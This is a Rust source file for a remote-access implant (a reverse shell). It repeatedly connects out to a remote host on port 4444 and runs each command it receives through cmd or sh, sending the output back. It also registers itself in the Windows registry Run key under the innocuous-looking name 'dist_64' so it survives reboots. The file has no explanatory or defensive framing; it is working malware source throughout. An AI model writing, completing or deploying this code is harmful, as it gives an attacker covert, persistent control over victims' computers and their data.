use std::net::TcpStream;
use std::process::Command;
use std::io::{Read, Write};
use std::thread;
use std::time::Duration;

struct Ip {
    ip_address: &'static str,
    port: u16,
}

impl Ip {
    fn new(ip_address: &'static str, port: u16) -> Self {
        Self { ip_address, port }
    }

    fn as_str(&self) -> String {
        format!("{}:{}", self.ip_address, self.port)
    }
}

fn handle_connection(mut stream: TcpStream) {
    println!("Connected to target");

    loop {
        let mut buffer = [0u8; 4096];

        match stream.read(&mut buffer) {
            Ok(size) if size == 0 => {
                println!("Connection closed by server.");
                break;
            }
            Ok(size) => {
                let cmd = String::from_utf8_lossy(&buffer[..size]);
                let cmd_str = cmd.trim(); // trim newline etc.

                if cmd_str == "exit" {
                    let _ = stream.write_all(b"Closing connection.\n");
                    break;
                }

                let output = if cfg!(target_os = "windows") {
                    Command::new("cmd").args(["/C", cmd_str]).output()
                } else {
                    Command::new("sh").arg("-c").arg(cmd_str).output()
                };

                match output {
                    Ok(output) => {
                        let _ = stream.write_all(&output.stdout);
                        let _ = stream.write_all(&output.stderr);
                    }
                    Err(e) => {
                        let msg = format!("Command failed: {}\n", e);
                        let _ = stream.write_all(msg.as_bytes());
                    }
                }
            }
            Err(e) => {
                println!("Read error: {}", e);
                break;
            }
        }
    }
}

fn add_to_startup() -> std::io::Result<()> {
    use winreg::enums::*;
    use winreg::RegKey;
    use std::env;
    use std::path::Path;

    let exe_path = env::current_exe()?;

    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let path = Path::new("Software")
        .join("Microsoft")
        .join("Windows")
        .join("CurrentVersion")
        .join("Run");
    let (key, _disp) = hkcu.create_subkey(&path)?;

    key.set_value("dist_64", &exe_path.to_string_lossy().to_string())?;

    Ok(())
}

fn main() {
    #![windows_subsystem = "windows"]
    if let Err(e) = add_to_startup() {
        eprintln!("Failed to add to startup: {}", e);
    }

    let address = Ip::new("", 4444);

    loop {
        match TcpStream::connect(address.as_str()) { //connecting
            Ok(stream) => {  //above also matches the result of the attempt
                handle_connection(stream);
            }
            Err(_) => {
                println!("retr");
                thread::sleep(Duration::from_secs(5));
            }
        }
    }
}